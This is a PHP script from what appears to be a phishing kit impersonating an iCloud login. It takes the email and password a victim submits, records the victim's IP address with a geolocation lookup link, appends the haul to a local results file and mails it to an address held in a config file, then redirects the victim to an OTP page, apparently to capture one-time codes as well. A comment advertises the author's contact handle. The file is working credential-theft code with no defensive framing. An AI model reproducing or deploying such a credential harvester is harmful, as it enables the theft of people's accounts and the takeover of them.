<?php
$Cashout = getenv("REMOTE_ADDR");

$message .= "
+----/!\----<.![+] icloud mail access [1]  [+]!.>---/!\----+
 [email]           : ".$_POST['email']."
 [PASS]           : ".$_POST['password']."
-------------------------------------------------
+----/!\----<.![+] IP   [+]!.>---/!\----+
https://geoiptool.com/en/?ip=".$_SERVER['REMOTE_ADDR']."

+- Contact Me IF YOU NEED HELP : @ro0tM8n -+>
\n";
$text = fopen('./rezlt.txt', 'a');
fwrite($text, $message);
include './config.php';
mail("$email","icloud login",$message);
$xxx = base64_encode(time().sha1($_SERVER['REMOTE_ADDR'].$_SERVER['HTTP_USER_AGENT']).md5(uniqid(rand(), true)));
header("Location: ./otp.php?$xxx");
?>

